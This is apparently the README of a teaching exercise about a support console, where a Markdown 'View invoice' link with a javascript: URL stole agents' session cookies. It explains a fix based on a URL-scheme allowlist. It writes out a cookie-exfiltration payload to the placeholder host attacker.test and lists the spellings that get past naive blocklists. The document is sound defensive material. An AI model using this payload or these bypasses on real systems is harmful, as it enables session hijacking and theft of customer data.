# 089 · A "View invoice" link in a customer message logged support agents' sessions into an attacker's server

## Problem
An online shop's support console renders customer messages from a small
Markdown subset, so customers can paste links to orders and receipts. The
renderer was reviewed after an earlier XSS bug and escapes all HTML: a
message containing `<script>` or `<img onerror=...>` shows up as harmless
text.

An attacker opened tickets with a polite message and a link,
`[View invoice](javascript:location='https://attacker.test/?c='+document.cookie)`.
In the console it looked like any other blue "View invoice" link. Agents who
clicked it sent their session cookie to the attacker, who then used the
console to issue refunds and read customers' addresses.

## Root cause
HTML escaping protects against **markup**, not against **URLs that are code**.
The renderer put the link target into `href="..."` after escaping it, and a
`javascript:` URL contains nothing dangerous to escape: even the quotes,
escaped to `&#x27;`, are decoded back by the browser before it runs the
script. Other schemes (`data:`, `vbscript:`) behave similarly in some
browsers.

A naive blocklist (`url.startswith("javascript:")`) is not enough either,
because browsers clean the URL before reading its scheme: they ignore case,
strip leading spaces and control characters, and delete tabs and newlines
anywhere, so `JaVaScRiPt:`, `" javascript:"`, `"\x01javascript:"` and
`"java<TAB>script:"` all run.

## Solution
`safe_render` in `solution.py` vets every link target with `safe_href`:

1. `browser_view_of_url` cleans the URL the way the WHATWG URL parser does
   (strip leading and trailing C0 controls and spaces, remove every tab and
   newline).
2. `url_scheme` reads the scheme from the cleaned string (a letter, then
   letters, digits, `+ - .`, then `:`). A colon after a path, query or
   fragment does not count, so `search?q=a:b` stays relative.
3. Only `http`, `https`, `mailto` and relative URLs are allowed; anything
   else becomes `href="#"`. The link text is kept so the agent still sees
   what the customer sent.
4. The cleaned form is what goes into the page, so the browser parses
   exactly the string that was checked. It is still HTML-escaped, so a `"`
   cannot break out of the attribute, and links get
   `rel="nofollow noopener noreferrer"`.

`naive_render` keeps the original behaviour for comparison.

## Trade-offs
- An allowlist will block legitimate custom schemes (`tel:`, `slack:`,
  app deep links). Add them deliberately, never `javascript:`, `data:`,
  `vbscript:` or `file:`.
- This is a tiny renderer for one Markdown feature. A real Markdown library
  plus an HTML sanitizer with URL-scheme filtering (for example, the
  sanitizer configs of markdown-it or bleach-style allowlists) covers images,
  autolinks and raw HTML, which each need the same check.
- A Content-Security-Policy without `'unsafe-inline'` blocks `javascript:`
  URLs as a second layer; it does not replace validating the URL.
- `HttpOnly` session cookies would have stopped this particular payload
  from reading the cookie, but a script running in the console can still
  act as the agent. Fix the link, then also set `HttpOnly`.

## Run
```bash
python -m unittest -v test_solution.py
```
